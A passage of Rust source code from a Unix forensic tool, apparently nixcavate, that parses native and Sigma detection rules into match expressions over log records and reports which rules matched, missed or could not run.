//! Detection rules over parsed records: nixcavate's own small format, Sigma rules, and IOC lists.
//!
//! All three become one representation ([`Rule`]): which artifacts a rule looks at, and a
//! boolean expression of tests on record fields. Field names go through the detection view
//! (`schema`), so `process.command_line` is the command of a history line, a sudo record and
//! an audit `EXECVE` alike.
//!
//! What is supported is a deliberate subset: single-record tests (equality, lists, `contains`,
//! `startswith`, `endswith`, regular expressions, numeric comparisons, `exists`) joined with
//! and, or and not. A rule that needs anything else (aggregation, correlation, a Sigma
//! modifier outside the subset) is rejected with the reason, and listed as rejected. It is
//! never loaded with the unsupported part ignored: a rule that silently matches less than it
//! says would be read as "this was checked".

use crate::findings::Finding;
use crate::schema;
use crate::threat::{Confidence, Level};
use aho_corasick::{AhoCorasick, AhoCorasickBuilder};
use regex::{Regex, RegexBuilder};
use serde::Serialize;
use serde_json::{Map, Value};
use std::collections::BTreeMap;
use std::fs;
use std::path::{Path, PathBuf};

#[derive(Debug)]
enum Op {
    Equals,
    Contains,
    StartsWith,
    EndsWith,
    Regex,
    Greater,
    GreaterOrEqual,
    Less,
    LessOrEqual,
    Exists,
}

/// One value a field is compared with. Text is held lower-cased unless the test is cased.
#[derive(Debug)]
enum Want {
    Text(String),
    Pattern(Regex),
    Number(f64),
    Flag(bool),
}

#[derive(Debug)]
struct Test {
    /// A detection field, or `*` for "any text in the record" (Sigma keywords).
    field: String,
    op: Op,
    wants: Vec<Want>,
    /// Every value must match (`|all`), instead of any.
    all: bool,
    cased: bool,
}

#[derive(Debug)]
enum Expr {
    And(Vec<Expr>),
    Or(Vec<Expr>),
    Not(Box<Expr>),
    Test(Test),
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, Serialize)]
#[serde(rename_all = "lowercase")]
pub enum Origin {
    Native,
    Sigma,
    Builtin,
}

#[derive(Debug)]
pub struct Rule {
    pub id: String,
    pub title: String,
    pub level: Level,
    pub confidence: Confidence,
    pub technique: String,
    pub tactic: String,
    pub category: String,
    pub validation: String,
    pub origin: Origin,
    /// The file the rule came from, for the report.
    pub pack: String,
    /// The artifacts whose records the rule is tried on; empty for every artifact.
    pub artifacts: Vec<String>,
    /// Why the rule can never match in a Unix collection, when that is so (Sigma log sources
    /// nixcavate has no telemetry for). Such a rule is loaded and reported, never evaluated.
    pub unavailable: Option<String>,
    expr: Expr,
}

/// A rule file that could not be used, or one rule in it.
#[derive(Clone, Debug, Serialize)]
pub struct Rejected {
    pub pack: String,
    pub rule: String,
    pub reason: String,
}

/// How a loaded rule fared in one run.
#[derive(Clone, Debug, Serialize)]
pub struct RuleStatus {
    pub id: String,
    pub title: String,
    pub origin: Origin,
    pub pack: String,
    /// `matched`, `no_match`, or `ineligible`.
    pub status: &'static str,
    /// For an ineligible rule: what the evidence lacks.
    pub reason: String,
    pub matches: u64,
}

#[derive(Default)]
pub struct RuleSet {
    pub rules: Vec<Rule>,
    pub rejected: Vec<Rejected>,
}

fn lower(text: &str, cased: bool) -> String {
    if cased {
        text.to_string()
    } else {
        text.to_lowercase()
    }
}

/// `*` and `?` as Sigma writes them, anywhere in a value.
fn has_wildcard(text: &str) -> bool {
    text.contains(['*', '?'])
}

impl Test {
    /// Compares one text value with one wanted value.
    fn text_matches(&self, have: &str, want: &Want) -> bool {
        let have_cased;
        let have = if self.cased {
            have
        } else {
            have_cased = have.to_lowercase();
            have_cased.as_str()
        };
        match (want, &self.op) {
            (Want::Pattern(pattern), _) => pattern.is_match(have),
            (Want::Text(want), Op::Equals) if has_wildcard(want) => {
                nixcavate_source::glob::wildcard(want.as_bytes(), have.as_bytes())
            }
            (Want::Text(want), Op::Equals) => have == want,
            (Want::Text(want), Op::Contains) => have.contains(want.as_str()),
            (Want::Text(want), Op::StartsWith) => have.starts_with(want.as_str()),
            (Want::Text(want), Op::EndsWith) => have.ends_with(want.as_str()),
            (Want::Number(want), Op::Equals) => have.trim().parse::<f64>().is_ok_and(|n| n == *want),
            (Want::Flag(want), Op::Equals) => have == if *want { "true" } else { "false" },
            _ => false,
        }
    }

    fn value_matches(&self, have: &Value, want: &Want) -> bool {
        match have {
            Value::Array(items) => items.iter().any(|item| self.value_matches(item, want)),
            Value::Number(number) => {
                let have = number.as_f64().unwrap_or(f64::NAN);
                let numeric = |want: f64| match self.op {
                    Op::Equals => have == want,
                    Op::Greater => have > want,
                    Op::GreaterOrEqual => have >= want,
                    Op::Less => have < want,
                    Op::LessOrEqual => have <= want,
                    _ => false,
                };
                match want {
                    Want::Number(want) => numeric(*want),
                    Want::Text(_) | Want::Pattern(_) => self.text_matches(&number.to_string(), want),
                    Want::Flag(_) => false,
                }
            }
            Value::Bool(flag) => match want {
                Want::Flag(want) => flag == want,
                _ => self.text_matches(if *flag { "true" } else { "false" }, want),
            },
            Value::String(text) => match (want, &self.op) {
                (Want::Number(want), Op::Greater | Op::GreaterOrEqual | Op::Less | Op::LessOrEqual) => {
                    text.trim().parse::<f64>().is_ok_and(|have| match self.op {
                        Op::Greater => have > *want,
                        Op::GreaterOrEqual => have >= *want,
                        Op::Less => have < *want,
                        _ => have <= *want,
                    })
                }
                _ => self.text_matches(text, want),
            },
            Value::Object(_) | Value::Null => false,
        }
    }

    fn matches(&self, record: &Value) -> bool {
        if self.field == "*" {
            // Keywords: any text anywhere in the record.
            let mut texts = Vec::new();
            strings(record, &mut texts);
            let found = |want: &Want| texts.iter().any(|text| self.text_matches(text, want));
            return if self.all { self.wants.iter().all(found) } else { self.wants.iter().any(found) };
        }
        let value = schema::field(record, &self.field);
        if matches!(self.op, Op::Exists) {
            let wanted = !matches!(self.wants.first(), Some(Want::Flag(false)));
            return value.is_some() == wanted;
        }
        let Some(value) = value else { return false };
        let found = |want: &Want| self.value_matches(&value, want);
        if self.all {
            self.wants.iter().all(found)
        } else {
            self.wants.iter().any(found)
        }
    }
}

fn strings<'a>(value: &'a Value, out: &mut Vec<&'a str>) {
    match value {
        Value::String(text) => out.push(text),
        Value::Array(items) => items.iter().for_each(|item| strings(item, out)),
        Value::Object(map) => {
            map.iter().filter(|(key, _)| *key != "artifact" && *key != "host").for_each(|(_, v)| strings(v, out))
        }
        _ => {}
    }
}

impl Expr {
    fn matches(&self, record: &Value) -> bool {
        match self {
            Expr::And(parts) => parts.iter().all(|part| part.matches(record)),
            Expr::Or(parts) => parts.iter().any(|part| part.matches(record)),
            Expr::Not(inner) => !inner.matches(record),
            Expr::Test(test) => test.matches(record),
        }
    }

    /// The first field the expression needs that records of `artifact` cannot hold. An `or`
    /// needs one branch that can match; a negated test needs nothing.
    fn missing(&self, artifact: &str) -> Option<&str> {
        match self {
            Expr::And(parts) => parts.iter().find_map(|part| part.missing(artifact)),
            Expr::Or(parts) => {
                let gaps: Vec<Option<&str>> = parts.iter().map(|part| part.missing(artifact)).collect();
                if gaps.iter().any(Option::is_none) {
                    None
                } else {
                    gaps.into_iter().flatten().next()
                }
            }
            Expr::Not(_) => None,
            Expr::Test(test) => {
                (test.field != "*" && !schema::provides(artifact, &test.field)).then_some(test.field.as_str())
            }
        }
    }
}

impl Rule {
    pub fn applies_to(&self, artifact: &str) -> bool {
        self.unavailable.is_none() && (self.artifacts.is_empty() || self.artifacts.iter().any(|a| a == artifact))
    }

    pub fn matches(&self, record: &Value) -> bool {
        self.expr.matches(record)
    }

    /// The finding for a record this rule matched.
    pub fn finding(&self, record: &Value) -> Finding {
        let mut finding = Finding::of_record(record, if self.origin == Origin::Sigma { "sigma" } else { "rule" });
        finding.severity = self.level;
        finding.confidence = self.confidence;
        finding.id = self.id.clone();
        finding.category = self.category.clone();
        finding.technique = self.technique.clone();
        finding.tactic = self.tactic.clone();
        finding.title = self.title.clone();
        finding.reasoning = format!("the record matches rule `{}` from {}", self.id, self.pack);
        finding.validation = self.validation.clone();
        finding
    }

    /// Why the rule cannot match anything in a run that parsed `artifacts`, if so: its log
    /// source has no telemetry here, none of its artifacts was parsed, or a field it needs is
    /// one no parsed artifact has.
    pub fn ineligible(&self, parsed: &[&str]) -> Option<String> {
        if let Some(reason) = &self.unavailable {
            return Some(reason.clone());
        }
        let candidates: Vec<&str> = if self.artifacts.is_empty() {
            parsed.to_vec()
        } else {
            self.artifacts.iter().map(String::as_str).filter(|a| parsed.contains(a)).collect()
        };
        if candidates.is_empty() {
            let wanted = if self.artifacts.is_empty() { "any artifact".to_string() } else { self.artifacts.join(", ") };
            return Some(format!("no records of the artifacts it reads were parsed ({wanted})"));
        }
        // Eligible when the records of one parsed artifact can hold every field it needs.
        let gaps: Vec<Option<&str>> = candidates.iter().map(|artifact| self.expr.missing(artifact)).collect();
        if gaps.iter().any(Option::is_none) {
            return None;
        }
        let mut missing: Vec<&str> = gaps.into_iter().flatten().collect();
        missing.sort_unstable();
        missing.dedup();
        Some(format!("no parsed artifact has the field {}", missing.join(", ")))
    }
}

const OPS: [(&str, Op); 12] = [
    ("contains", Op::Contains),
    ("startswith", Op::StartsWith),
    ("endswith", Op::EndsWith),
    ("regex", Op::Regex),
    ("re", Op::Regex),
    ("gt", Op::Greater),
    ("gte", Op::GreaterOrEqual),
    ("lt", Op::Less),
    ("lte", Op::LessOrEqual),
    ("exists", Op::Exists),
    ("equals", Op::Equals),
    ("eq", Op::Equals),
];

fn op_named(name: &str) -> Option<Op> {
    OPS.iter().find(|(known, _)| *known == name).map(|(_, op)| match op {
        Op::Contains => Op::Contains,
        Op::StartsWith => Op::StartsWith,
        Op::EndsWith => Op::EndsWith,
        Op::Regex => Op::Regex,
        Op::Greater => Op::Greater,
        Op::GreaterOrEqual => Op::GreaterOrEqual,
        Op::Less => Op::Less,
        Op::LessOrEqual => Op::LessOrEqual,
        Op::Exists => Op::Exists,
        Op::Equals => Op::Equals,
    })
}

/// Builds one test from a field, its modifiers and the YAML value. Errors name what is not supported.
fn test(field: &str, modifiers: &[&str], value: &Value) -> Result<Test, String> {
    let (mut op, mut all, mut cased) = (Op::Equals, false, false);
    for modifier in modifiers {
        match *modifier {
            "all" => all = true,
            "cased" => cased = true,
            // Case-insensitive matching is already the default.
            "i" | "nocase" => {}
            other => op = op_named(other).ok_or_else(|| format!("modifier `{other}` is not supported"))?,
        }
    }
    let values: Vec<&Value> = match value {
        Value::Array(items) => items.iter().collect(),
        other => vec![other],
    };
    if values.is_empty() {
        return Err(format!("`{field}` has an empty list of values"));
    }
    let mut wants = Vec::new();
    for value in values {
        wants.push(match (value, &op) {
            (Value::String(text), Op::Regex) => {
                let built = RegexBuilder::new(text).case_insensitive(!cased).size_limit(1 << 20).build();
                Want::Pattern(built.map_err(|e| format!("`{field}`: not a regular expression: {e}"))?)
            }
            (_, Op::Regex) => return Err(format!("`{field}`: a regular expression must be text")),
            (Value::Null, Op::Equals) => {
                // `field: null` means the field is absent.
                op = Op::Exists;
                Want::Flag(false)
            }
            (Value::Bool(flag), Op::Exists | Op::Equals) => Want::Flag(*flag),
            (Value::Number(number), _) => Want::Number(number.as_f64().unwrap_or(f64::NAN)),
            (Value::String(text), Op::Greater | Op::GreaterOrEqual | Op::Less | Op::LessOrEqual) => {
                Want::Number(text.trim().parse().map_err(|_| format!("`{field}`: `{text}` is not a number"))?)
            }
            (Value::String(text), Op::Exists) => Want::Flag(text != "false"),
            (Value::String(text), _) => Want::Text(lower(text, cased)),
            (Value::Bool(flag), _) => Want::Text(flag.to_string()),
            (other, _) => return Err(format!("`{field}`: a value must be text, a number or true/false, not {other}")),
        });
    }
    // Wildcards in a `contains`, `startswith` or `endswith` value are not literal in Sigma;
    // rather than guess, say so.
    if !matches!(op, Op::Equals | Op::Regex) && wants.iter().any(|w| matches!(w, Want::Text(t) if has_wildcard(t))) {
        return Err(format!("`{field}`: a wildcard inside a contains, startswith or endswith value is not supported"));
    }
    Ok(Test { field: field.to_string(), op, wants, all, cased })
}

/// A map of tests, all of which must hold. Keys are `field`, `field|modifier|...`, or the
/// short native form `field_modifier` (`command_regex`, `status_gte`).
fn tests_of(map: &Map<String, Value>, field_name: &dyn Fn(&str) -> Result<String, String>) -> Result<Expr, String> {
    let mut parts = Vec::new();
    for (key, value) in map {
        let mut pieces = key.split('|');
        let mut field = pieces.next().unwrap_or("").trim();
        let mut modifiers: Vec<&str> = pieces.map(str::trim).collect();
        if modifiers.is_empty() {
            // `command_contains_all` -> command, [contains, all]
            while let Some((head, tail)) = field.rsplit_once('_') {
                if tail == "all" || tail == "cased" || op_named(tail).is_some() && tail != "eq" && tail != "re" {
                    modifiers.insert(0, tail);
                    field = head;
                } else {
                    break;
                }
            }
        }
        if field.is_empty() {
            return Err(format!("`{key}` names no field"));
        }
        parts.push(Expr::Test(test(&field_name(field)?, &modifiers, value)?));
    }
    Ok(Expr::And(parts))
}

fn text_field<'a>(map: &'a Map<String, Value>, key: &str) -> &'a str {
    map.get(key).and_then(Value::as_str).unwrap_or("")
}

fn list_field(map: &Map<String, Value>, key: &str) -> Vec<String> {
    match map.get(key) {
        Some(Value::String(one)) => vec![one.clone()],
        Some(Value::Array(items)) => items.iter().filter_map(|v| v.as_str().map(str::to_string)).collect(),
        _ => Vec::new(),
    }
}

fn object<'a>(value: &'a Value, what: &str) -> Result<&'a Map<String, Value>, String> {
    value.as_object().ok_or_else(|| format!("`{what}` must be a map of field: value"))
}

/// The short field names of the native format: the detection view's names, plus `command`,
/// `path`, `ip` and `status` for the fields rules use most.
fn native_field(name: &str) -> Result<String, String> {
    Ok(match name {
        "command" | "command_line" => "process.command_line",
        "path" => "file.path",
        "ip" | "source_ip" | "client_ip" => "source.ip",
        "status" => "http.response.status_code",
        "url" | "url_path" => "url.path",
        "method" => "http.request.method",
        "any" | "keyword" | "keywords" => "*",
        other => other,
    }
    .to_string())
}

/// One rule in nixcavate's own format.
fn native_rule(map: &Map<String, Value>, pack: &str, origin: Origin) -> Result<Rule, String> {
    const KEYS: [&str; 16] = [
        "id",
        "title",
        "description",
        "artifact",
        "artifacts",
        "severity",
        "level",
        "confidence",
        "attack",
        "technique",
        "tactic",
        "category",
        "match",
        "not",
        "any",
        "validation",
    ];
    if let Some(unknown) = map.keys().find(|key| !KEYS.contains(&key.as_str())) {
        return Err(format!("unknown key `{unknown}`"));
    }
    let id = text_field(map, "id");
    if id.is_empty() {
        return Err("a rule needs an `id`".into());
    }
    let mut parts = Vec::new();
    if let Some(matching) = map.get("match") {
        parts.push(tests_of(object(matching, "match")?, &native_field)?);
    }
    if let Some(any) = map.get("any") {
        let options = any.as_array().ok_or("`any` must be a list of maps")?;
        let options: Result<Vec<Expr>, String> =
            options.iter().map(|option| tests_of(object(option, "any")?, &native_field)).collect();
        parts.push(Expr::Or(options?));
    }
    if parts.is_empty() {
        return Err("a rule needs `match` or `any`".into());
    }
    if let Some(not) = map.get("not") {
        parts.push(Expr::Not(Box::new(tests_of(object(not, "not")?, &native_field)?)));
    }
    let level_text = map.get("severity").or_else(|| map.get("level")).and_then(Value::as_str).unwrap_or("medium");
    let level = Level::parse(level_text).ok_or_else(|| format!("unknown severity `{level_text}`"))?;
    let confidence = match text_field(map, "confidence") {
        "" | "medium" => Confidence::Medium,
        "high" => Confidence::High,
        "low" => Confidence::Low,
        other => return Err(format!("unknown confidence `{other}`")),
    };
    let mut artifacts = list_field(map, "artifact");
    artifacts.extend(list_field(map, "artifacts"));
    if let Some(unknown) = artifacts.iter().find(|a| nixcavate_artifacts::find(a).is_none() && *a != "suspicious-files")
    {
        return Err(format!("unknown artifact `{unknown}`; see `nixcavate list`"));
    }
    let technique = map.get("attack").or_else(|| map.get("technique")).and_then(Value::as_str).unwrap_or("");
    let title = text_field(map, "title");
    Ok(Rule {
        id: id.to_string(),
        title: if title.is_empty() { id.to_string() } else { title.to_string() },
        level,
        confidence,
        technique: technique.to_string(),
        tactic: text_field(map, "tactic").to_string(),
        category: text_field(map, "category").to_string(),
        validation: text_field(map, "validation").to_string(),
        origin,
        pack: pack.to_string(),
        artifacts,
        unavailable: None,
        expr: Expr::And(parts),
    })
}

/// Sigma field names and the detection field each one is. A Sigma field not listed is looked
/// up under its own name, which lets rules written for nixcavate use raw record fields.
const SIGMA_FIELDS: [(&str, &str); 34] = [
    ("CommandLine", "process.command_line"),
    ("cmdline", "process.command_line"),
    ("Image", "process.executable"),
    ("exe", "process.executable"),
    ("ParentImage", "process.parent.executable"),
    ("ParentCommandLine", "process.parent.command_line"),
    ("ProcessName", "process.name"),
    ("comm", "process.name"),
    ("User", "user.name"),
    ("user", "user.name"),
    ("uid", "user.id"),
    ("CurrentDirectory", "process.working_directory"),
    ("cwd", "process.working_directory"),
    ("SourceIp", "source.ip"),
    ("src_ip", "source.ip"),
    ("c-ip", "source.ip"),
    ("DestinationIp", "destination.ip"),
    ("dst_ip", "destination.ip"),
    ("DestinationPort", "destination.port"),
    ("dst_port", "destination.port"),
    ("TargetFilename", "file.path"),
    ("FileName", "file.path"),
    ("cs-method", "http.request.method"),
    ("sc-status", "http.response.status_code"),
    ("c-uri", "url.original"),
    ("cs-uri", "url.original"),
    ("cs-uri-stem", "url.path"),
    ("c-uri-path", "url.path"),
    ("cs-uri-query", "url.original"),
    ("c-useragent", "user_agent.original"),
    ("cs-user-agent", "user_agent.original"),
    ("type", "event.type"),
    ("Message", "message"),
    ("message", "message"),
];

fn sigma_field(name: &str) -> Result<String, String> {
    // Audit `EXECVE` arguments are joined into one command line here, so a rule on single
    // arguments cannot be evaluated faithfully.
    let argument =
        name.strip_prefix('a').is_some_and(|rest| !rest.is_empty() && rest.chars().all(|c| c.is_ascii_digit()));
    if argument {
        return Err(format!(
            "field `{name}` (one audit EXECVE argument) is not available: arguments are parsed as one command line"
        ));
    }
    Ok(SIGMA_FIELDS.iter().find(|(sigma, _)| *sigma == name).map_or(name, |(_, canon)| canon).to_string())
}

/// The artifacts a Sigma log source is, or why nixcavate has no telemetry for it.
fn sigma_logsource(source: &Map<String, Value>) -> Result<Vec<String>, String> {
    let get = |key: &str| text_field(source, key).to_ascii_lowercase();
    let (product, category, service) = (get("product"), get("category"), get("service"));
    if !product.is_empty()
        && !["linux", "macos", "unix", "freebsd", "aix", "solaris", "esxi"].contains(&product.as_str())
    {
        return Err(format!("log source product `{product}` is not a Unix system"));
    }
    let list = |ids: &[&str]| Ok(ids.iter().map(|id| id.to_string()).collect());
    match (category.as_str(), service.as_str()) {
        ("process_creation", _) => list(&[
            "audit-log",
            "bash-history",
            "zsh-history",
            "fish-history",
            "sudo-log",
            "sudo-io",
            "auth-log",
            "live-processes",
            "cloud-remote-exec",
            "cron",
            "at-jobs",
            "systemd-units",
        ]),
        ("webserver" | "proxy" | "web", _) => {
            list(&["web-access-log", "haproxy-log", "squid-access-log", "modsec-audit-log"])
        }
        (_, "auditd") => list(&["audit-log"]),
        (_, "auth" | "sshd" | "sudo" | "pam") => list(&["auth-log", "journald", "sudo-log"]),
        (_, "syslog" | "cron" | "guacamole" | "clamav" | "vsftpd") => list(&["syslog", "journald"]),
        (_, "modsecurity") => list(&["modsec-audit-log"]),
        ("", "") if !product.is_empty() => list(&["syslog", "journald", "auth-log"]),
        ("file_event" | "file_create" | "file_delete" | "file_change" | "file_rename", _) => {
            Err("file events need file-monitoring telemetry, which a collection does not hold".into())
        }
        ("network_connection" | "dns" | "dns_query" | "firewall", _) => {
            Err(format!("log source category `{category}` needs network telemetry, which a collection does not hold"))
        }
        _ => Err(format!("log source (category `{category}`, service `{service}`) has no matching artifact")),
    }
}

/// One named selection of a Sigma `detection`: a map (all of), a list of maps (any of), or a
/// list of words (keywords, any of).
fn sigma_selection(value: &Value) -> Result<Expr, String> {
    match value {
        Value::Object(map) => sigma_map(map),
        Value::Array(items) if items.iter().all(Value::is_object) => {
            let options: Result<Vec<Expr>, String> =
                items.iter().map(|item| sigma_map(item.as_object().expect("checked above"))).collect();
            Ok(Expr::Or(options?))
        }
        Value::Array(items) if items.iter().all(|i| i.is_string() || i.is_number()) => {
            Ok(Expr::Test(test("*", &["contains"], value)?))
        }
        _ => Err("a selection must be a map, a list of maps or a list of keywords".into()),
    }
}

fn sigma_map(map: &Map<String, Value>) -> Result<Expr, String> {
    let mut parts = Vec::new();
    for (key, value) in map {
        let mut pieces = key.split('|');
        let name = pieces.next().unwrap_or("").trim();
        let modifiers: Vec<&str> = pieces.map(str::trim).collect();
        let field = sigma_field(name)?;
        let built = test(&field, &modifiers, value)?;
        // A history line has no image path: `Image|endswith: /find` is also the command `find`.
        let by_name = (field == "process.executable" && matches!(built.op, Op::EndsWith)).then(|| {
            let names: Vec<Value> = built
                .wants
                .iter()
                .filter_map(|w| match w {
                    Want::Text(text) => text.strip_prefix('/').filter(|n| !n.contains('/')).map(Value::from),
                    _ => None,
                })
                .collect();
            names
        });
        match by_name.filter(|names| !names.is_empty() && names.len() == built.wants.len()) {
            Some(names) => {
                let command = test("process.command_word", &[], &Value::Array(names))?;
                parts.push(Expr::Or(vec![Expr::Test(built), Expr::Test(command)]));
            }
            None => parts.push(Expr::Test(built)),
        }
    }
    Ok(Expr::And(parts))
}

/// A Sigma `condition` as an expression over the named selections.
struct Condition<'a> {
    tokens: Vec<String>,
    at: usize,
    selections: &'a BTreeMap<String, Value>,
}

impl Condition<'_> {
    fn peek(&self) -> Option<&str> {
        self.tokens.get(self.at).map(String::as_str)
    }

    fn next(&mut self) -> Option<String> {
        let token = self.tokens.get(self.at).cloned();
        self.at += 1;
        token
    }

    fn or(&mut self) -> Result<Expr, String> {
        let mut parts = vec![self.and()?];
        while self.peek().is_some_and(|t| t.eq_ignore_ascii_case("or")) {
            self.at += 1;
            parts.push(self.and()?);
        }
        Ok(if parts.len() == 1 { parts.remove(0) } else { Expr::Or(parts) })
    }

    fn and(&mut self) -> Result<Expr, String> {
        let mut parts = vec![self.not()?];
        while self.peek().is_some_and(|t| t.eq_ignore_ascii_case("and")) {
            self.at += 1;
            parts.push(self.not()?);
        }
        Ok(if parts.len() == 1 { parts.remove(0) } else { Expr::And(parts) })
    }

    fn not(&mut self) -> Result<Expr, String> {
        if self.peek().is_some_and(|t| t.eq_ignore_ascii_case("not")) {
            self.at += 1;
            return Ok(Expr::Not(Box::new(self.not()?)));
        }
        self.atom()
    }

    fn named(&self, pattern: &str) -> Result<Vec<Expr>, String> {
        let names: Vec<&String> = if pattern == "them" {
            self.selections.keys().filter(|name| !name.starts_with('_')).collect()
        } else {
            self.selections
                .keys()
                .filter(|name| nixcavate_source::glob::wildcard(pattern.as_bytes(), name.as_bytes()))
                .collect()
        };
        if names.is_empty() {
            return Err(format!("the condition names `{pattern}`, which is not a selection"));
        }
        names.into_iter().map(|name| sigma_selection(&self.selections[name])).collect()
    }

    fn atom(&mut self) -> Result<Expr, String> {
        let token = self.next().ok_or("the condition ends early")?;
        match token.as_str() {
            "(" => {
                let inner = self.or()?;
                if self.next().as_deref() != Some(")") {
                    return Err("the condition has an unclosed `(`".into());
                }
                Ok(inner)
            }
            ")" => Err("the condition has a stray `)`".into()),
            quantifier
                if ["1", "any", "all"].contains(&quantifier)
                    && self.peek().is_some_and(|t| t.eq_ignore_ascii_case("of")) =>
            {
                self.at += 1;
                let pattern = self.next().ok_or("`of` needs a selection name")?;
                let parts = self.named(&pattern)?;
                Ok(if quantifier == "all" { Expr::And(parts) } else { Expr::Or(parts) })
            }
            count if count.chars().all(|c| c.is_ascii_digit()) => {
                Err(format!("`{count} of ...` (a count above 1) is not supported"))
            }
            name => {
                let mut parts = self.named(name)?;
                Ok(parts.remove(0))
            }
        }
    }
}

fn sigma_condition(text: &str, selections: &BTreeMap<String, Value>) -> Result<Expr, String> {
    if text.contains('|') {
        return Err("the condition aggregates (`| count()`, `| near`), which is not supported".into());
    }
    let spaced = text.replace('(', " ( ").replace(')', " ) ");
    let tokens: Vec<String> = spaced.split_whitespace().map(str::to_string).collect();
    let mut condition = Condition { tokens, at: 0, selections };
    let expr = condition.or()?;
    if condition.at < condition.tokens.len() {
        return Err(format!(
            "the condition has text it cannot read after `{}`",
            condition.tokens[..condition.at].join(" ")
        ));
    }
    Ok(expr)
}

/// One Sigma rule. A rule whose log source has no telemetry in a Unix collection is returned
/// with `unavailable` set; a rule that uses anything outside the supported subset is an error.
fn sigma_rule(map: &Map<String, Value>, pack: &str) -> Result<Rule, String> {
    if map.contains_key("correlation") || text_field(map, "type") == "correlation" {
        return Err("correlation rules are not supported".into());
    }
    if map.get("action").is_some() {
        return Err("rule collections (`action: global`) are not supported".into());
    }
    let title = text_field(map, "title");
    let id = match text_field(map, "id") {
        "" => title,
        id => id,
    };
    if id.is_empty() {
        return Err("the rule has no id and no title".into());
    }
    let detection = map.get("detection").and_then(Value::as_object).ok_or("the rule has no `detection`")?;
    if detection.contains_key("timeframe") {
        return Err("`timeframe` (matching over a time window) is not supported".into());
    }
    let condition = match detection.get("condition") {
        Some(Value::String(text)) => text.clone(),
        Some(Value::Array(_)) => return Err("a list of conditions is not supported".into()),
        _ => return Err("the detection has no `condition`".into()),
    };
    let selections: BTreeMap<String, Value> =
        detection.iter().filter(|(key, _)| *key != "condition").map(|(k, v)| (k.clone(), v.clone())).collect();
    let empty = Map::new();
    let source = map.get("logsource").and_then(Value::as_object).unwrap_or(&empty);
    let (artifacts, unavailable) = match sigma_logsource(source) {
        Ok(artifacts) => (artifacts, None),
        Err(reason) => (Vec::new(), Some(reason)),
    };
    // A rule that cannot run here is still parsed far enough to be reported, not to be evaluated.
    let expr = match (&unavailable, sigma_condition(&condition, &selections)) {
        (_, Ok(expr)) => expr,
        (Some(_), Err(_)) => Expr::Or(Vec::new()),
        (None, Err(reason)) => return Err(reason),
    };
    let tags = list_field(map, "tags");
    let technique = tags
        .iter()
        .filter_map(|tag| {
            tag.to_ascii_lowercase().strip_prefix("attack.t").map(|rest| format!("T{}", rest.to_ascii_uppercase()))
        })
        .find(|t| t[1..].chars().next().is_some_and(|c| c.is_ascii_digit()))
        .unwrap_or_default();
    let tactic = tags
        .iter()
        .filter_map(|tag| tag.to_ascii_lowercase().strip_prefix("attack.").map(str::to_string))
        .find(|t| !t.starts_with('t') || !t[1..].chars().next().is_some_and(|c| c.is_ascii_digit()))
        .map(|t| t.replace(['_', '-'], " "))
        .unwrap_or_default();
    let level = Level::parse(text_field(map, "level")).unwrap_or(Level::Medium);
    Ok(Rule {
        id: id.to_string(),
        title: if title.is_empty() { id.to_string() } else { title.to_string() },
        level,
        confidence: match text_field(map, "status") {
            "stable" => Confidence::High,
            "experimental" | "deprecated" | "unsupported" => Confidence::Low,
            _ => Confidence::Medium,
        },
        technique,
        tactic,
        category: text_field(source, "category").to_string(),
        validation: list_field(map, "falsepositives")
            .first()
            .map(|fp| format!("Known false positives: {fp}"))
            .unwrap_or_default(),
        origin: Origin::Sigma,
        pack: pack.to_string(),
        artifacts,
        unavailable,
        expr,
    })
}

fn is_sigma(map: &Map<String, Value>) -> bool {
    map.contains_key("detection") || map.contains_key("logsource") || map.contains_key("correlation")
}

/// The YAML documents of a file. An empty document (a trailing `---`) is skipped.
fn documents(text: &str) -> Result<Vec<Value>, String> {
    let documents: Vec<Value> = serde_saphyr::from_multiple(text).map_err(|e| e.to_string())?;
    Ok(documents.into_iter().filter(|d| !d.is_null()).collect())
}

impl RuleSet {
    /// Adds the rules of one YAML text: a native rule, a list of them, `rules: [...]`, or one
    /// or more Sigma rules. Rules that cannot be used go to `rejected`, with the reason.
    pub fn add_text(&mut self, text: &str, pack: &str, origin: Origin) {
        let documents = match documents(text) {
            Ok(documents) => documents,
            Err(reason) => {
                self.rejected.push(Rejected {
                    pack: pack.into(),
                    rule: String::new(),
                    reason: format!("not YAML: {reason}"),
                });
                return;
            }
        };
        for document in documents {
            let items: Vec<Value> = match document {
                Value::Array(items) => items,
                Value::Object(mut map) => match map.remove("rules") {
                    Some(Value::Array(items)) => items,
                    Some(_) => {
                        self.rejected.push(Rejected {
                            pack: pack.into(),
                            rule: String::new(),
                            reason: "`rules` must be a list".into(),
                        });
                        continue;
                    }
                    None => vec![Value::Object(map)],
                },
                _ => {
                    self.rejected.push(Rejected {
                        pack: pack.into(),
                        rule: String::new(),
                        reason: "not a rule".into(),
                    });
                    continue;
                }
            };
            for item in items {
                let Some(map) = item.as_object() else {
                    self.rejected.push(Rejected {
                        pack: pack.into(),
                        rule: String::new(),
                        reason: "a rule must be a map".into(),
                    });
                    continue;
                };
                let name = match text_field(map, "id") {
                    "" => text_field(map, "title"),
                    id => id,
                }
                .to_string();
                let built = if is_sigma(map) { sigma_rule(map, pack) } else { native_rule(map, pack, origin) };
                match built {
                    Ok(rule) if self.rules.iter().any(|r| r.id == rule.id) => self.rejected.push(Rejected {
                        pack: pack.into(),
                        rule: name,
                        reason: "a rule with this id is already loaded".into(),
                    }),
                    Ok(rule) => self.rules.push(rule),
                    Err(reason) => self.rejected.push(Rejected { pack: pack.into(), rule: name, reason }),
                }
            }
        }
    }

    /// Adds a rule file, or every `.yml` and `.yaml` file below a directory (in name order).
    pub fn add_path(&mut self, path: &Path) -> Result<(), String> {
        let mut files = Vec::new();
        collect_yaml(path, &mut files, 0)?;
        files.sort();
        for file in files {
            let text = fs::read_to_string(&file).map_err(|e| format!("{}: {e}", file.display()))?;
            self.add_text(&text, &file.display().to_string(), Origin::Native);
        }
        Ok(())
    }

    /// How each rule fared: matched, eligible with no match, or ineligible and why.
    pub fn statuses(&self, parsed: &[&str], matches: &BTreeMap<String, u64>) -> Vec<RuleStatus> {
        self.rules
            .iter()
            .map(|rule| {
                let count = matches.get(&rule.id).copied().unwrap_or(0);
                let reason = rule.ineligible(parsed);
                RuleStatus {
                    id: rule.id.clone(),
                    title: rule.title.clone(),
                    origin: rule.origin,
                    pack: rule.pack.clone(),
                    status: match (&reason, count) {
                        (Some(_), _) => "ineligible",
                        (None, 0) => "no_match",
                        (None, _) => "matched",
                    },
                    reason: reason.unwrap_or_default(),
                    matches: count,
                }
            })
            .collect()
